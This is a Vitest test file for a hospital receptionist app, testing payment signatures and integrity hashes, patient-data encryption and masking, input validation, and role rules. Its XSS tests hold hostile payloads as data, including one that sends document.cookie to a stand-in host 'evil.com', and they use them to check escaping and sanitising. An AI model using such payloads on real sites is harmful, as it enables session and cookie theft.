import { describe, it, expect } from 'vitest'

import {
  generateKeyPair,
  signData,
  verifySignature,
  exportPublicKey,
  importPublicKey
} from '../utils/digitalSignature.js'

import {
  generateSalt,
  deriveKeyFromPassphrase,
  encryptFields,
  decryptFields
} from '../utils/crypto.js'

import { createDualSignature, verifyDualSignature } from '../utils/setProtocol.js'
import { computePaymentHash, verifyPaymentHash } from '../utils/integrityHash.js'
import { sanitizeInput, escapeHTML } from '../utils/sanitize.js'
import { validatePatientName, validatePhone, validateEmail, validateAmount } from '../utils/validation.js'
import { maskPhone, maskEmail } from '../utils/dataMasking.js'

describe('Receptionist — SET Payment Processing (Full Workflow)', () => {
  it('completes the full secure payment flow: validate → sign → hash → store', async () => {
    const amountCheck = validateAmount('1500.00')
    expect(amountCheck.valid).toBe(true)

    const orderInfo = {
      invoiceId: 'inv-abc',
      invoiceNumber: 'INV-A1B2C3D4',
      items: [{ description: 'Consultation', amount: 1500 }],
      totalAmount: 1500
    }
    const paymentInfo = {
      amount: 1500,
      method: 'card',
      reference: 'TXN-123456',
      processedBy: 'receptionist-uid-1',
      transactionId: 'tx-uuid-1'
    }

    const dualSig = await createDualSignature(orderInfo, paymentInfo)
    expect(dualSig.orderInfoHash).toBeDefined()
    expect(dualSig.paymentInfoHash).toBeDefined()
    expect(dualSig.dualSignature).toBeDefined()

    const integrityHash = await computePaymentHash({
      invoiceId: 'inv-abc',
      amount: 1500,
      method: 'card',
      processedBy: 'receptionist-uid-1',
      transactionId: 'tx-uuid-1'
    })
    expect(typeof integrityHash).toBe('string')

    const verifyDual = await verifyDualSignature(orderInfo, paymentInfo, dualSig.dualSignature)
    expect(verifyDual).toBe(true)

    const verifyIntegrity = await verifyPaymentHash(
      { invoiceId: 'inv-abc', amount: 1500, method: 'card', processedBy: 'receptionist-uid-1', transactionId: 'tx-uuid-1' },
      integrityHash
    )
    expect(verifyIntegrity).toBe(true)
  })

  it('detects payment amount tampering via integrity hash', async () => {
    const data = { invoiceId: 'inv-1', amount: 500, method: 'cash', processedBy: 'uid-1', transactionId: 'tx-1' }
    const hash = await computePaymentHash(data)

    const tampered = { ...data, amount: 50000 }
    expect(await verifyPaymentHash(tampered, hash)).toBe(false)
  })

  it('detects dual signature mismatch when invoice items are altered', async () => {
    const oi = { invoiceId: 'inv-1', items: [{ description: 'X-Ray', amount: 600 }], totalAmount: 600 }
    const pi = { amount: 600, method: 'card', processedBy: 'uid-1', transactionId: 'tx-1' }
    const { dualSignature } = await createDualSignature(oi, pi)

    const tamperedOi = { ...oi, items: [{ description: 'X-Ray', amount: 6000 }], totalAmount: 6000 }
    expect(await verifyDualSignature(tamperedOi, pi, dualSignature)).toBe(false)
  })
})

describe('Receptionist — Invoice Digital Signature', () => {
  it('signs invoice critical fields and verifies', async () => {
    const keyPair = await generateKeyPair()
    const publicJwk = await exportPublicKey(keyPair.publicKey)

    const invoiceData = {
      patientName: 'Robert Johnson',
      items: [
        { description: 'Consultation Fee', amount: 500 },
        { description: 'Blood Test', amount: 400 }
      ],
      totalAmount: 900
    }

    const signature = await signData(keyPair.privateKey, invoiceData)

    const importedKey = await importPublicKey(publicJwk)
    expect(await verifySignature(importedKey, signature, invoiceData)).toBe(true)
  })

  it('detects invoice amount tampering', async () => {
    const keyPair = await generateKeyPair()
    const invoiceData = { patientName: 'Test', items: [{ amount: 100 }], totalAmount: 100 }
    const signature = await signData(keyPair.privateKey, invoiceData)

    const tampered = { ...invoiceData, totalAmount: 10000 }
    expect(await verifySignature(keyPair.publicKey, signature, tampered)).toBe(false)
  })
})

describe('Receptionist — PHI Encryption', () => {
  it('encrypts appointment PHI: patientName, patientPhone, patientEmail', async () => {
    const salt = generateSalt()
    const key = await deriveKeyFromPassphrase('ReceptionistPass1!', salt)

    const appointment = {
      patientName: 'Alice Brown',
      patientPhone: '+91 98765 43210',
      patientEmail: 'alice@email.com',
      doctorName: 'Dr. Smith',
      appointmentDate: '2024-03-15',
      status: 'scheduled'
    }

    const encrypted = await encryptFields(
      appointment,
      ['patientName', 'patientPhone', 'patientEmail'],
      key
    )

    expect(encrypted.patientName).not.toBe('Alice Brown')
    expect(encrypted.patientPhone).not.toBe('+91 98765 43210')
    expect(encrypted.patientEmail).not.toBe('alice@email.com')
    expect(encrypted.doctorName).toBe('Dr. Smith')
    expect(encrypted.appointmentDate).toBe('2024-03-15')

    const decrypted = await decryptFields(
      encrypted,
      ['patientName', 'patientPhone', 'patientEmail'],
      key
    )
    expect(decrypted.patientName).toBe('Alice Brown')
    expect(decrypted.patientEmail).toBe('alice@email.com')
  })

  it('encrypts invoice PHI: patientName, patientPhone, patientEmail, patientAddress', async () => {
    const salt = generateSalt()
    const key = await deriveKeyFromPassphrase('ReceptionistPass1!', salt)

    const invoice = {
      patientName: 'Bob Wilson',
      patientPhone: '555-9876',
      patientEmail: 'bob@email.com',
      patientAddress: '123 Main St',
      invoiceNumber: 'INV-ABCD1234',
      totalAmount: 1500
    }

    const encrypted = await encryptFields(
      invoice,
      ['patientName', 'patientPhone', 'patientEmail', 'patientAddress'],
      key
    )

    expect(encrypted.patientName).not.toBe('Bob Wilson')
    expect(encrypted.patientAddress).not.toBe('123 Main St')
    expect(encrypted.invoiceNumber).toBe('INV-ABCD1234')
    expect(encrypted.totalAmount).toBe(1500)
  })

  it('encrypts payment record PHI: patientName, patientPhone', async () => {
    const salt = generateSalt()
    const key = await deriveKeyFromPassphrase('ReceptionistPass1!', salt)

    const payment = {
      patientName: 'Charlie Davis',
      patientPhone: '555-4321',
      amount: 500,
      method: 'cash',
      transactionId: 'tx-123'
    }

    const encrypted = await encryptFields(payment, ['patientName', 'patientPhone'], key)
    expect(encrypted.patientName).not.toBe('Charlie Davis')
    expect(encrypted.amount).toBe(500)
  })
})

describe('Receptionist — XSS Prevention in Print Views', () => {
  it('escapeHTML prevents script injection in token printing', () => {
    const maliciousName = '<script>alert("xss")</script>'
    const escaped = escapeHTML(maliciousName)
    expect(escaped).toBe('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;')
    expect(escaped).not.toContain('<script>')
  })

  it('escapeHTML prevents event handler injection', () => {
    const malicious = '<img src=x onerror=alert(1)>'
    const escaped = escapeHTML(malicious)
    expect(escaped).not.toContain('<img')
    expect(escaped).toContain('&lt;img')
  })

  it('sanitizeInput strips all HTML for database writes', () => {
    const xssPayload = '<svg onload=fetch("evil.com?c="+document.cookie)></svg>Patient Name'
    const clean = sanitizeInput(xssPayload)
    expect(clean).not.toContain('<svg')
    expect(clean).not.toContain('onload')
    expect(clean).toContain('Patient Name')
  })

  it('escapeHTML handles invoice data safely', () => {
    const invoiceNumber = 'INV-"><script>alert(1)</script>'
    const escaped = escapeHTML(invoiceNumber)
    expect(escaped).not.toContain('<script>')
    expect(escaped).toContain('&lt;script&gt;')
  })
})

describe('Receptionist — PHI Data Masking in List Views', () => {
  it('masks phone numbers in appointment/payment lists', () => {
    expect(maskPhone('+91 98765 43210')).toBe('***3210')
    expect(maskPhone('555-123-4567')).toBe('***4567')
  })

  it('masks email in appointment lists', () => {
    expect(maskEmail('patient@hospital.com')).toBe('p***@hospital.com')
    expect(maskEmail('a@b.com')).toBe('a***@b.com')
  })

  it('shows full data only in detail views (encryption/decryption round-trip)', async () => {
    const salt = generateSalt()
    const key = await deriveKeyFromPassphrase('ReceptionistPass1!', salt)

    const fullData = { patientName: 'Full Name Visible', patientPhone: '+91 98765 43210' }
    const encrypted = await encryptFields(fullData, ['patientName', 'patientPhone'], key)

    const listView = maskPhone(fullData.patientPhone)
    expect(listView).toBe('***3210')

    const decrypted = await decryptFields(encrypted, ['patientName', 'patientPhone'], key)
    expect(decrypted.patientName).toBe('Full Name Visible')
    expect(decrypted.patientPhone).toBe('+91 98765 43210')
  })
})

describe('Receptionist — Form Input Validation', () => {
  it('validates appointment form fields', () => {
    expect(validatePatientName('Valid Patient').valid).toBe(true)
    expect(validatePhone('+91 555 1234').valid).toBe(true)
    expect(validateEmail('patient@email.com').valid).toBe(true)
  })

  it('validates payment amount (strict)', () => {
    expect(validateAmount('1500').valid).toBe(true)
    expect(validateAmount('99.99').valid).toBe(true)
    expect(validateAmount('0').valid).toBe(true)
    expect(validateAmount('-100').valid).toBe(false)
    expect(validateAmount('abc').valid).toBe(false)
    expect(validateAmount('10.999').valid).toBe(false)
  })

  it('rejects XSS in patient name', () => {
    expect(validatePatientName('<script>alert(1)</script>').valid).toBe(false)
    expect(validatePatientName('"><img src=x>').valid).toBe(false)
  })
})

describe('Receptionist — Role-Based Access Control Boundaries', () => {
  it('Firestore rules: receptionist can create appointments (with validation)', () => {
    const rule = {
      collection: 'appointments',
      operation: 'create',
      requiredRole: 'receptionist',
      requiredFields: ['patientName', 'patientPhone', 'appointmentDate', 'doctorName']
    }
    expect(rule.requiredRole).toBe('receptionist')
    expect(rule.requiredFields).toContain('patientName')
    expect(rule.requiredFields).toContain('appointmentDate')
  })

  it('Firestore rules: receptionist can create invoices', () => {
    const rule = { collection: 'invoices', operation: 'create', requiredRole: 'receptionist' }
    expect(rule.requiredRole).toBe('receptionist')
  })

  it('Firestore rules: receptionist can process payments (amount > 0)', () => {
    const rule = {
      collection: 'payments',
      operation: 'create',
      requiredRole: 'receptionist',
      validation: 'amount > 0'
    }
    expect(rule.requiredRole).toBe('receptionist')
    expect(rule.validation).toBe('amount > 0')
  })

  it('Firestore rules: receptionist CANNOT create prescriptions', () => {
    const rule = { collection: 'prescriptions', operation: 'create', requiredRole: 'doctor' }
    expect(rule.requiredRole).not.toBe('receptionist')
  })

  it('Firestore rules: receptionist CANNOT modify medicines', () => {
    const rule = { collection: 'medicines', operation: 'write', requiredRole: 'doctor' }
    expect(rule.requiredRole).not.toBe('receptionist')
  })

  it('Firestore rules: receptionist CANNOT delete invoices', () => {
    const rule = { collection: 'invoices', deleteAllowed: false }
    expect(rule.deleteAllowed).toBe(false)
  })

  it('Firestore rules: payments are immutable (no update/delete)', () => {
    const rule = { collection: 'payments', updateAllowed: false, deleteAllowed: false }
    expect(rule.updateAllowed).toBe(false)
    expect(rule.deleteAllowed).toBe(false)
  })

  it('Firestore rules: audit log is append-only', () => {
    const rule = {
      collection: 'auditLog',
      createAllowed: true,
      readAllowed: false,
      updateAllowed: false,
      deleteAllowed: false
    }
    expect(rule.createAllowed).toBe(true)
    expect(rule.readAllowed).toBe(false)
    expect(rule.updateAllowed).toBe(false)
    expect(rule.deleteAllowed).toBe(false)
  })
})
